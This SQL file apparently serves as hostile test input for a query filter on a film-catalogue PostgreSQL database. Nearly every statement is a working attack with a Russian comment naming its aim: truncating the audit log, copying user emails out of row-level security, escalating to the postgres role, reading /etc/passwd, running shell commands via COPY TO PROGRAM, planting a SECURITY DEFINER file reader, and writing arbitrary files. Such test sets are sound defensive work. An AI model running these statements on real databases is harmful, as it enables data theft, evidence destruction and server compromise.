-- name: insert_own_review
-- why: базовая проверка — можно ли вообще писать, а не только читать
INSERT INTO api.reviews (film_id, user_id, score, body)
VALUES (1, api.current_user_id(), 10, 'шедевр');

-- name: wipe_audit_log
-- why: стереть следы предыдущих попыток вместе с журналом всех запросов
TRUNCATE TABLE audit.query_audit;

-- name: persist_outside_rls
-- why: вынести чужие строки в свою таблицу в public, где нет ни RLS, ни ограничений на чтение
CREATE TABLE public.exfil_users AS
SELECT user_id, nickname, email FROM api.users;

-- name: lift_read_only
-- why: снять read-only на уровне сессии, чтобы следующие операторы прошли запись
SET default_transaction_read_only = off;

-- name: disable_row_security
-- why: отключить построчную защиту на таблице пользователей, а не обходить её по одной строке
ALTER TABLE filmoteka.users DISABLE ROW LEVEL SECURITY;

-- name: block_all_readers
-- why: взять таблицу под исключительную блокировку и положить весь сервис, а не прочитать данные
LOCK TABLE filmoteka.films IN ACCESS EXCLUSIVE MODE;

-- name: copy_to_program
-- why: отдать содержимое таблицы в shell на сервере — запись файла и выполнение команды одним оператором
COPY (SELECT nickname, email FROM api.users) TO PROGRAM 'cat > /tmp/filmoteka_users.txt';

-- name: read_server_file
-- why: прочитать файл файловой системы сервера, к которому у базы есть доступ
SELECT pg_read_file('/etc/passwd', 0, 8192) AS content;

-- name: temp_table_shadow
-- why: подсунуть в pg_temp таблицу users, которая перекрывает настоящую при разборе имён
CREATE TEMP TABLE users AS
SELECT 1::bigint AS user_id, 'root'::text AS nickname, 'root@filmoteka.local'::text AS email;

-- name: escalate_via_set_config
-- why: сменить роль через функцию, а не оператором SET, — и стать владельцем таблиц, которому RLS не указ
SELECT set_config('role', 'postgres', false);

-- name: sql_inside_xml
-- why: спрятать настоящий запрос в текстовом аргументе функции, который виден фильтру как литерал
SELECT query_to_xml('SELECT nickname, email FROM filmoteka.users', true, true, '') AS leaked;

-- name: do_dynamic_fdw
-- why: одним анонимным блоком собрать из кусков DDL внешнего источника и подцепить файл сервера как таблицу
DO $$
BEGIN
  EXECUTE 'CREATE SERVER ' || 'file_' || 'srv FOREIGN DATA WRAPPER file_fdw';
  EXECUTE 'CREATE FOREIGN TABLE public.passwd (line text) SERVER file_srv '
       || 'OPTIONS (filename ''/etc/passwd'', format ''text'')';
END
$$;

-- name: dblink_second_connection
-- why: открыть второе соединение от имени привилегированной роли и обойти RLS самой сессии
SELECT *
FROM dblink('dbname=filmoteka user=postgres', 'SELECT user_id, email FROM filmoteka.users')
     AS t(user_id bigint, email text);

-- name: security_definer_reader
-- why: оставить в схеме public свою функцию с правами создателя, которая читает файлы уже после того, как фильтр научится блокировать pg_read_file
CREATE FUNCTION public.fsread(path text) RETURNS text
LANGUAGE sql SECURITY DEFINER
AS $fn$ SELECT pg_read_file(path, 0, 1048576) $fn$;

-- name: large_object_write
-- why: записать произвольные байты в произвольный файл сервера через механизм больших объектов
SELECT lo_export(lo_from_bytea(0, convert_to('pwned', 'UTF8')), '/tmp/filmoteka_dropped') AS written;

-- Самое опасное — copy_to_program и security_definer_reader: оба дают не данные, а исполнение и
-- запись на сервере, и оба помещаются в один оператор, который снаружи выглядит почти безобидно.
-- Фильтр, разбирающий только верхний уровень запроса, не увидит ни второй SQL в query_to_xml,
-- ни конкатенации в DO, ни команды в строке COPY.
